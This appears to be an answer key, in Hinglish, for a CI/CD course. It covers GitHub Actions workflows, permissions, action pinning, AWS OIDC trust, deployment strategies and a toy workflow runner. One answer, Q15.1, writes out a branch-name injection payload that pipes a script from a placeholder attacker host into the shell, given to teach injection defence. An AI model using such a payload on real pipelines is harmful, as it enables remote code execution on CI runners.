### Q13.1
```yaml file=.github/workflows/haath.yml
name: haath se
on:
  workflow_dispatch:
    inputs:
      shabd:
        description: Kya bolna hai
        type: string
        default: namaste
permissions: {}
jobs:
  bolo:
    runs-on: ubuntu-latest
    timeout-minutes: 2
    steps:
      - env:
          SHABD: ${{ inputs.shabd }}
        run: echo "suna $SHABD"
```
```vsh
actionlint .github/workflows/haath.yml && echo "theek"
```
`permissions: {}` = token ko kuch bhi ijazat nahi. Is job ko chahiye bhi nahi. Input ko `env` se liya, seedha `run` mein nahi. Ek jaal: `run: echo "suna: x"` likhoge to YAML toot jayega, kyunki `: ` (colon aur space) YAML ke liye khaas hai. Tab `run: |` lo aur command agli line par likho.
### Q13.2
Workflows ek saath chal sakte hain. Jobs bhi ek saath, jab tak `needs` na ho, aur har job **alag computer** par. Steps ek ke baad ek, **usi** computer par. Isliye file steps ke beech apne aap milti hai, jobs ke beech artifact se bhejni padti hai.
### Q13.3
PR wali branch par push hote hi CI do baar chalega: ek `push` ka, ek `pull_request` ka. Time aur paisa doguna. Ilaaj: `push` mein `branches: [main]`. Aur ek farak: `push` sirf tumhari branch jaanchta hai, `pull_request` main ke saath judi hui haalat.
### Q13.4
```yaml file=.github/workflows/node.yml
name: node
on:
  push:
    branches: [main]
  pull_request:
permissions:
  contents: read
jobs:
  jaanch:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      # v7.0.1
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          persist-credentials: false
      # v7.2.0
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce
        with:
          node-version: "24"
          cache: npm
      - run: npm ci
      - run: npm test
```
```vsh
actionlint .github/workflows/node.yml && echo "theek"
```
`npm ci` lock file se bilkul wahi packages lagata hai. `npm install` lock file badal bhi sakta hai.
### Q13.5
Pehle **har step ka time** dekho (run ke page par likha hota hai). Aksar 2 step 80% le rahe hote hain. Phir: packages ka cache, test ko do-teen job mein baanto, dheeme 10 test dhoondo (`pytest --durations=10`), sirf badle hisse ke test, bhaari browser test alag job ya raat ko. Bina naape bada runner khareedna aakhri kadam hai.
### Q14.1
```yaml file=.github/workflows/m.yml
name: matrix
on: pull_request
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    continue-on-error: ${{ matrix.kachcha == true }}
    strategy:
      fail-fast: false
      matrix:
        python: ["3.13", "3.14"]
        redis: ["7", "8"]
        exclude:
          - python: "3.13"
            redis: "7"
        include:
          - python: "3.15"
            redis: "8"
            kachcha: true
    services:
      redis:
        image: redis:${{ matrix.redis }}
        ports: ["6379:6379"]
    steps:
      - env:
          V: ${{ matrix.python }} / ${{ matrix.redis }}
        run: echo "$V"
```
```vsh
actionlint .github/workflows/m.yml && echo "theek: 2x2 - 1 + 1 = 4 job"
```
### Q14.2
```bash file=badla.sh
api_badla() { grep -qv '^docs/' && echo true || echo false; }
```
```sh
. ./badla.sh
printf 'docs/a.md\ndocs/b.md\n' | api_badla
printf 'dukaan/bill.py\n' | api_badla
printf 'docs/a.md\ndukaan/bill.py\n' | api_badla
printf '' | api_badla
```
`-v` = jo line `docs/` se shuru **nahi** hoti. Ek bhi mili to test chalana hai. `if` ke andar ka logic script mein ho to aise jaancha ja sakta hai, YAML mein nahi.
### Q14.3
(a) na cache na artifact seedha: npm ka download folder cache karo aur `npm ci` chalao. (b) artifact. (c) artifact, taaki deploy job **wahi** folder le. (d) cache.
### Q14.4
```python file=mahina.py
from datetime import date, timedelta

def agla_mahina(aaj: date) -> date:
    """Agle mahine ki pehli tareekh."""
    return (aaj.replace(day=28) + timedelta(days=4)).replace(day=1)
```
```python pytest
from datetime import date
import pytest
from mahina import agla_mahina

@pytest.mark.parametrize("aaj, sahi", [
    (date(2026, 1, 31), date(2026, 2, 1)),
    (date(2026, 2, 28), date(2026, 3, 1)),
    (date(2026, 12, 31), date(2027, 1, 1)),
])
def test_agla(aaj, sahi):
    assert agla_mahina(aaj) == sahi
```
Bug aksar `aaj.replace(month=aaj.month + 1)` hota hai: 31 January ko 31 February nahi milta. Do sabak: tareekh ko bahar se lo (argument), aur test mein mushkil tareekh khud likho.
### Q14.5
Ek ke baad ek: 10 min. Ek saath: 6 min (sabse lamba). Build ko `needs: test` tab jab build mehnga ho ya usse kuch bahar jata ho (image push). Warna saath chalne do, aur aakhri `jaanch` job teeno ka intezaar kare.
### Q15.1
```yaml norun
- env:
    BRANCH: ${{ github.head_ref }}
  run: echo "branch $BRANCH"
```
Hamlavar branch ka naam rakhega jaise `x";curl${IFS}chor.example|sh;"`. Branch naam mein space nahi chalta, isliye `${IFS}` jaisi chaal. Git aise naam maan leta hai. Env mein aane par woh sirf text hai.
### Q15.2
```python file=sha_jaanch.py
import re

def jaancho(text):
    out = []
    for n, line in enumerate(text.splitlines(), 1):
        m = re.match(r"\s*-?\s*uses:\s*(\S+)", line)
        if not m or m[1].startswith("./"):
            continue
        naam, _, ref = m[1].partition("@")
        if not re.fullmatch(r"[0-9a-f]{40}", ref):
            out.append(n)
    return out
```
```python pytest
import pytest
from sha_jaanch import jaancho

@pytest.mark.parametrize("line, bura", [
    ("- uses: actions/checkout@" + "a1" * 20, False),
    ("- uses: actions/checkout@v7", True),
    ("  uses: ./.github/actions/taiyaar", False),
    ("- uses: actions/checkout", True),
    ("- uses: a/b@" + "a1" * 19, True),        # adhoora sha
    ("- run: echo uses: x@v1", False),
])
def test_jaanch(line, bura):
    assert bool(jaancho(line)) == bura
```
### Q15.3
- lint: `contents: read`
- release: `contents: write`
- PR par comment: `pull-requests: write` (code padhna ho to `contents: read` bhi)
- AWS deploy: `id-token: write`, `contents: read`

Baaki sab apne aap band ho jaate hain jab ek bhi permission likh do.
### Q15.4
```json file=trust.json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": {"Federated":
"arn:aws:iam::111122223333:oidc-provider/token.actions.githubusercontent.com"
    },
    "Action": "sts:AssumeRoleWithWebIdentity",
    "Condition": {"StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
      "token.actions.githubusercontent.com:sub":
        "repo:dukaan@101/api@202:environment:production"
    }}
  }]
}
```
```python
import json

shart = json.load(open("trust.json"))["Statement"][0]["Condition"]
shart = {k.split(":")[-1]: v for k, v in shart["StringEquals"].items()}

def milta(token):
    return all(token.get(k) == v for k, v in shart.items())

R, aud = "repo:dukaan@101/api@202", "sts.amazonaws.com"
print("production:", milta({"aud": aud,
                            "sub": f"{R}:environment:production"}))
print("PR:", milta({"aud": aud, "sub": f"{R}:pull_request"}))
```
Yahan sirf shart ki jaanch hai, asli AWS nahi. `StringEquals` lo, `StringLike` aur `*` nahi. Aur GitHub mein `production` environment par sirf `main` ko ijazat do, warna koi bhi branch `environment: production` likh degi.
### Q15.5
1. Apna package: aaj hi update, test, deploy.
2. Base image: `FROM` ka naya digest lo, dobara build. Isiliye har hafte rebuild ka schedule rakho.
3. Fix nahi hai: dekho hum woh hissa use karte hain? Bahar se pahunch sakta hai? Bachav lagao (feature band, network rok), ignore list mein **kaaran aur tareekh** ke saath likho, 30 din mein phir dekho.
### Q16.1
```bash file=smoke.sh
#!/usr/bin/env bash
# smoke.sh <url> <version>
set -uo pipefail
for i in 1 2 3 4 5; do
  jawab="$(curl -fsS --max-time 3 "$1/health" 2>/dev/null)"
  if [ "$jawab" = "ok $2" ]; then echo "smoke pass (koshish $i)"; exit 0; fi
  sleep 0.2
done
echo "smoke fail, aakhri jawab: '${jawab:-kuch nahi}'"; exit 1
```
```sh
mkdir -p s && echo "ok v7" > s/health
python3 -m http.server 18521 --bind 127.0.0.1 -d s >/dev/null 2>&1 &
until curl -s -o /dev/null http://127.0.0.1:18521/; do sleep 0.2; done
bash smoke.sh http://127.0.0.1:18521 v7
bash smoke.sh http://127.0.0.1:18521 v8 || echo "exit $?"
bash smoke.sh http://127.0.0.1:18522 v7 || echo "exit $?"
kill $!
```
### Q16.2
```bash file=safai.sh
set -euo pipefail
chalu="$(basename "$(readlink server/current)")"
ls -1t server/releases | tail -n +4 | while read -r r; do
  if [ "$r" = "$chalu" ]; then echo "chalu hai, chhoda: $r"; continue; fi
  rm -rf "server/releases/${r:?}" && echo "hataya: $r"
done
```
```sh
mkdir -p server/releases
for i in 1 2 3 4 5 6; do mkdir server/releases/v$i; \
  touch -t 20260101010$i server/releases/v$i; done
ln -s releases/v2 server/current
bash safai.sh
ls server/releases
```
`-t` samay se sajata hai, naam se nahi (`v10` naam mein `v2` se pehle aata). Rollback ke baad chalu version purana ho sakta hai, isliye uski alag jaanch.
### Q16.3
1. Naya code deploy karo jo har naye user mein `phone` bhare.
2. Purani khaali rows chhote dher mein bharo (1000-1000), beech mein saans lo.
3. PostgreSQL mein `CHECK (phone IS NOT NULL) NOT VALID` jodo, phir `VALIDATE CONSTRAINT`. Isse table lambe samay tak band nahi hoti.
4. Phir `SET NOT NULL`, aur woh `CHECK` hata do.

Har kadam se pehle `lock_timeout` lagao, taaki taala na mile to migration khud haat jaye, poori site line mein na khadi rahe.
### Q16.4
Data kam (10 rows par sab tez), config ya secret ka farak, ek hi copy chalti hai (prod mein 4, session ka jhagda), asli trafik aur ek saath log, bahar ki service ka asli khaata, permission (IAM) alag. Isliye staging ke baad bhi canary aur smoke test chahiye.
### Q16.5
Jab: tests par bharosa ho, deploy chhote hon, smoke test aur apne aap rollback ho, alarm 5 minute mein bol de, aur feature flag ho. Paise ya kanoon wala system ho, ya wapas na ho sakne wali migration ho, to insaan ki haan rakho.
### Q17.1
```python
PATA = 30
plans = {
    "recreate": [(0, 0, 100)] * 2 + [(0, 100, 0)] * PATA
                + [(0, 0, 100)] * 2,
    "rolling": [(75, 25, 0), (50, 50, 0), (25, 75, 0)]
               + [(0, 100, 0)] * (PATA - 3)
               + [(50, 50, 0), (75, 25, 0)],
    "blue-green": [(0, 100, 0)] * PATA,
    "canary": [(95, 5, 0)] * PATA,
}
for naam, plan in plans.items():
    print(naam, round(sum(v2 * 0.2 + band for _, v2, band in plan)))
```
Recreate sabse bura, par ab rolling aur blue-green bhi 600 ke paas. Sabak: tareeka utna hi achha hai jitna tez tumhara alarm. Canary mein 30 minute baad bhi 30 hi log pareshan.
### Q17.2
```python
class BlueGreen:
    def __init__(self, v):
        self.sets, self.live = {"blue": v, "green": None}, "blue"

    @property
    def khaali(self):
        return "green" if self.live == "blue" else "blue"

    def deploy(self, v):
        self.sets[self.khaali] = v          # live ko chhua nahi

    def switch(self, health):
        v = self.sets[self.khaali]
        if v is None or not health(v):
            return f"mana: {v} theek nahi, live {self.sets[self.live]}"
        self.live = self.khaali
        return f"live {v} ({self.live})"

    def wapas(self):
        self.live = self.khaali
        return f"live {self.sets[self.live]} ({self.live})"

bg = BlueGreen("v1")
bg.deploy("v2"); print(bg.switch(lambda v: v != "v2"))
bg.deploy("v3"); print(bg.switch(lambda v: v != "v2"))
print(bg.wapas())
```
### Q17.3
```python
def faisla(purana, naya, kam_se_kam=200):
    if naya["n"] < kam_se_kam:
        return "ruko: data kam"
    if naya["error"] > 0.01 and naya["error"] > 2 * purana["error"]:
        return "WAPAS: error"
    if naya["p95"] > 1.5 * purana["p95"]:
        return "WAPAS: dheema"
    return "aage badho"

p = {"n": 9000, "error": 0.005, "p95": 200}
for naya in ({"n": 50, "error": 0, "p95": 900},
             {"n": 500, "error": 0.004, "p95": 210},
             {"n": 500, "error": 0.004, "p95": 340},
             {"n": 500, "error": 0.05, "p95": 190}):
    print(faisla(p, naya))
```
Purane ko **usi waqt** ke purane se milao, kal ke number se nahi. Shaam ko sab dheema hota hai.
### Q17.4
(a) Recreate, raat ko. Saral jeetta hai. (b) Blue-green ya canary, turant wapsi ke saath, aur dark launch se hisaab pehle milao. (c) Dark launch, phir flag se 5% log. (d) Rolling, kuch copy ek waqt mein.
### Q17.5
Rolling ke waqt dono version zinda. HTML v1 ka, jisme `app.a1b2.js` likha hai, par request v2 server par gayi jahan sirf `app.c3d4.js` hai. Ilaaj: static files CDN ya storage (S3 jaisi jagah) par rakho aur purane version ki files kuch din mat hatao. File naam mein hash ho to dono saath reh sakti hain.
### Q18.1
```yaml norun
production:
  stage: deploy
  needs: [test]
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == "main"
  script: [./scripts/deploy.sh]
```
Manzoori ke liye GitLab mein `when: manual` ya protected environment.
### Q18.2
```python
git = {"api": {"copies": 2}}
cluster = {"api": {"copies": 9}, "purana": {"copies": 1}}

def milao(dry_run=False):
    plan = [("theek karo" if n in cluster else "banao", n)
            for n, c in git.items() if cluster.get(n) != c]
    plan += [("hatao", n) for n in cluster if n not in git]
    if not dry_run:
        for kya, n in plan:
            if kya == "hatao":
                del cluster[n]
            else:
                cluster[n] = dict(git[n])
    return plan

print("dry:", milao(dry_run=True), "| cluster:", len(cluster))
print("asli:", milao(), "| cluster:", len(cluster))
```
Pehle plan banao, phir karo. `terraform plan` aur Argo ka "diff" isi soch par bane hain.
### Q18.3
Pull. Push mein pipeline ke paas cluster ki chaabi hoti hai. Pipeline mein ghusa to production mein ghusa. Pull mein cluster ke andar ka robot bahar jaakar git padhta hai, bahar se andar ka darwaza khulta hi nahi. Par git repo hi ab chaabi hai: us par ruleset, review aur 2FA zaroori.
### Q18.4
Kadam: (1) `scripts/test.sh` banao, `set -euo pipefail` ke saath, wahi lines daalo. (2) CI ke variable env ya argument se lo, `${{ }}` nahi. (3) Apne computer par chalao. (4) YAML mein bas `run: ./scripts/test.sh`. (5) shellcheck CI mein jodo.

Fayde: apne computer par chalta hai, jaancha ja sakta hai, GitHub se GitLab jaana aasaan.
### Q18.5
```python
import yaml

text = """
stages: [test, deploy]
lint: {stage: tset, script: [ruff check .]}
live: {stage: deploy, needs: [lnit], script: [./d.sh]}
"""
KHAAS = {"stages", "default", "variables", "include", "workflow"}
d = yaml.safe_load(text)
jobs = {k: v for k, v in d.items()
        if k not in KHAAS and not k.startswith(".")}
for naam, j in jobs.items():
    if j.get("stage", "test") not in d["stages"]:
        print(f"{naam}: stage {j['stage']!r} hai hi nahi")
    for n in j.get("needs", []):
        if n not in jobs:
            print(f"{naam}: needs {n!r} naam ka job nahi")
```
GitLab ka apna **CI Lint** page aur editor yeh sab aur bahut kuch pakadta hai. Yahan idea samajhna tha.
### R3.1
Event: kab chale. Workflow: poori YAML file. Job: ek alag computer par kaam. Step: job ka ek kadam. Runner: woh computer. Action: kisi ka likha taiyaar step.
### R3.2
Cache: raftaar ke liye, kho sakta hai (pip downloads). Artifact: is run ka nateeja, agle job ya insaan ko chahiye (test report, build).
### R3.3
Check ka naam job aur matrix se banta hai, jaise `test (3.13)`. 3.13 hataya to woh naam kabhi aayega hi nahi, PR intezaar karta rahega. `jaanch` ka naam kabhi nahi badalta, woh baaki sab ke nateeje dekh kar ek haan/na deta hai.
### R3.4
`pull_request`: fork ka code, bina secrets, sirf padhne wala token. `pull_request_target`: main wali workflow file, secrets aur likhne wale token ke saath. Khatra tab shuru jab usme PR ka code checkout karke **chalaya** jaye.
### R3.5
Staging par jaancha image A. Prod ke liye build dobara hua, usi raat ek package ka naya version aaya, image B bani. B ko kisi ne jaancha hi nahi, aur wahi tooti.
### R3.6
1. `price_paise` column jodo (khaali chalega). 2. Naya code dono mein likhe, padhe purane se. Purani rows bharo. 3. Padhna `price_paise` se shuru karo, purane mein likhna band. 4. Agle deploy mein `price` hatao.
### R3.7
40 mein se 0 ya 1 error kismat hai. 0.5% wale mein bhi 1 aa sakta hai, 5% wale mein bhi 0 aa sakta hai. Data itna ho ki farak kismat se alag dikhe.
### R3.8
```yaml file=.github/workflows/tag.yml
name: tag
on:
  push:
    tags: ["v*"]
permissions:
  contents: read
jobs:
  bolo:
    runs-on: ubuntu-latest
    timeout-minutes: 2
    steps:
      - run: echo "naya version $GITHUB_REF_NAME"
```
```vsh
actionlint .github/workflows/tag.yml && echo "theek"
```
`GITHUB_REF_NAME` pehle se env mein hota hai, `${{ }}` chahiye hi nahi.
### P3
Runner. Dekho kitna chhota hai:
```python file=runner.py
import os, re, subprocess, sys, tempfile
from graphlib import CycleError, TopologicalSorter
from pathlib import Path

import yaml


def bharo(text, ctx):
    """${{ needs.x.result }} jaisi cheez ko value se badalta hai."""
    def ek(m):
        naam = m[1].strip()
        v = ctx
        for tukda in naam.split("."):
            if not isinstance(v, dict) or tukda not in v:
                raise SystemExit(f"yeh runner nahi samjha: {naam}")
            v = v[tukda]
        return str(v)
    return re.sub(r"\$\{\{(.*?)\}\}", ek, str(text))


def env_jodo(purana, naya, ctx):
    return {**purana, **{k: bharo(v, ctx) for k, v in (naya or {}).items()}}


def job_chalao(naam, job, env, ctx):
    print(f"== {naam}")
    env = env_jodo(env, job.get("env"), ctx)
    with tempfile.NamedTemporaryFile("r+", suffix=".out") as out:
        for i, s in enumerate(job["steps"], 1):
            if "uses" in s:
                print(f"   skip  {s['uses'].split('@')[0]} (uses)")
                continue
            ctx_step = {**ctx, "env": env}
            e = env_jodo(env, s.get("env"), ctx_step)
            naam_step = s.get("name", f"step {i}")
            r = subprocess.run(
                ["bash", "-e", "-c", bharo(s["run"], ctx_step)],
                env={**os.environ, **e, "GITHUB_OUTPUT": out.name},
                capture_output=True, text=True)
            if r.returncode:
                print(f"   FAIL  {naam_step} (exit {r.returncode})")
                return "failure"
            print(f"   ok    {naam_step}")
    return "success"


def main(path):
    # PyYAML `on:` ko True bana deta hai (Chapter 5). Hume jobs hi chahiye
    wf = yaml.safe_load(Path(path).read_text())
    jobs = wf["jobs"]
    needs = {}
    for n, j in jobs.items():
        x = j.get("needs", [])
        needs[n] = [x] if isinstance(x, str) else x
        for k in needs[n]:
            if k not in jobs:
                raise SystemExit(f"{n}: needs {k} naam ka job nahi")
    try:
        kram = list(TopologicalSorter(needs).static_order())
    except CycleError as e:
        raise SystemExit("gol chakkar: " + " -> ".join(e.args[1]))
    env = env_jodo({}, wf.get("env"), {})
    haal = {}
    for n in kram:
        ctx = {"needs": {k: {"result": haal[k]} for k in needs[n]},
               "env": env}
        hamesha = "always()" in str(jobs[n].get("if", ""))
        if not hamesha and any(haal[k] != "success" for k in needs[n]):
            print(f"== {n}: skipped")
            haal[n] = "skipped"
            continue
        haal[n] = job_chalao(n, jobs[n], env, ctx)
    print(", ".join(f"{k}: {v}" for k, v in haal.items()))
    return any(v == "failure" for v in haal.values())


if __name__ == "__main__":
    sys.exit(main(sys.argv[1]))
```
Chhoti app aur uske script. Logic YAML mein nahi:
```python file=bill.py
def bill(items, gst=5):
    return round(sum(items) * (100 + gst) / 100)
```
```python file=test_bill.py
from bill import bill

assert bill([80, 20]) == 105
assert bill([]) == 0
print("test pass")
```
```bash file=scripts/build.sh
#!/usr/bin/env bash
set -euo pipefail
v="${1:?version do}"
mkdir -p "dabbe/$v"
cp bill.py "dabbe/$v/"
echo "ok $v" > "dabbe/$v/health"
```
```yaml file=.github/workflows/ci.yml
name: ci
on:
  push:
    branches: [main]
  pull_request:
  merge_group:
permissions:
  contents: read
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
env:
  PYTHONDONTWRITEBYTECODE: "1"
jobs:
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      # v7.0.1
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          persist-credentials: false
      - name: Syntax
        run: python3 -c "import ast; ast.parse(open('bill.py').read())"
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      # v7.0.1
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          persist-credentials: false
      - name: Tests
        run: python3 test_bill.py
  build:
    needs: [lint, test]
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      # v7.0.1
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          persist-credentials: false
      - name: Dabba
        run: bash scripts/build.sh "${GITHUB_SHA:-local}"
  jaanch:
    needs: [lint, test, build]
    if: ${{ always() }}
    runs-on: ubuntu-latest
    timeout-minutes: 2
    steps:
      - name: Sab theek?
        env:
          NATEEJE: >-
            ${{ needs.lint.result }}
            ${{ needs.test.result }}
            ${{ needs.build.result }}
        run: |
          for n in $NATEEJE; do [ "$n" = success ]; done
```
```yaml file=.github/workflows/deploy.yml
name: deploy
on:
  push:
    branches: [main]
  workflow_dispatch:
    inputs:
      version:
        description: Wapas jaane ke liye purana SHA
        type: string
        required: true
permissions: {}
env:
  VERSION: ${{ inputs.version || github.sha }}
jobs:
  staging:
    if: ${{ github.event_name == 'push' }}
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: staging
    concurrency: {group: deploy-staging, cancel-in-progress: false}
    permissions: {contents: read, id-token: write}
    steps:
      # v7.0.1
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          persist-credentials: false
      - run: ./scripts/deploy.sh staging "$VERSION"
  production:
    needs: staging
    if: ${{ !cancelled() && needs.staging.result != 'failure' }}
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: production
    concurrency: {group: deploy-production, cancel-in-progress: false}
    permissions: {contents: read, id-token: write}
    steps:
      # v7.0.1
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          persist-credentials: false
      - id: app
        run: ./scripts/deploy.sh production "$VERSION"
      - run: ./scripts/smoke.sh production "$VERSION"
      - name: Wapas
        if: ${{ failure() && steps.app.outcome != 'skipped' }}
        run: ./scripts/rollback.sh production
```
Hara run, phir ek test tod kar:
```vsh
git init -q && actionlint && echo "dono workflow theek"
python runner.py .github/workflows/ci.yml
cat dabbe/local/health
```
```vsh fail
printf 'def bill(items, gst=5):\n    return sum(items)\n' > bill.py
python runner.py .github/workflows/ci.yml; echo "exit $?"
```
Gol chakkar:
```yaml file=gol.yml
jobs:
  a: {needs: b, steps: [{run: ls}]}
  b: {needs: a, steps: [{run: ls}]}
```
```vsh fail
python runner.py gol.yml
```
- Runner ka dil teen cheezein hain: kram (`needs`), haal (`success` / `failure` / `skipped`), aur `bash -e`. Asli wala isi ke upar naya computer, secrets, log aur cache jodta hai.
- Hamare runner mein saare jobs **ek hi folder** mein chale. GitHub par `build` job ko alag khaali computer milta. Wahan se `dabbe/` ko aage bhejne ke liye artifact ya registry chahiye.
- `if:` mein yeh runner sirf `always()` samajhta hai. Baaki shartein abhi nahi padhta.
- `jaanch` test fail hone par bhi chala, aur usne laal bola. Ruleset mein sirf `jaanch` likho.
- `deploy.yml` mein rollback par `staging` job `skipped` hota hai. Aam taur par uske baad wala bhi chhoot jata, isliye `production` ki shart mein likha ki `failure` na ho to chalo.
- `deploy.sh`, `smoke.sh`, `rollback.sh` Chapter 16 wale hain, tumhare server ke hisaab se. Yeh workflow GitHub par chalaya nahi gaya, sirf actionlint se jaancha hai.
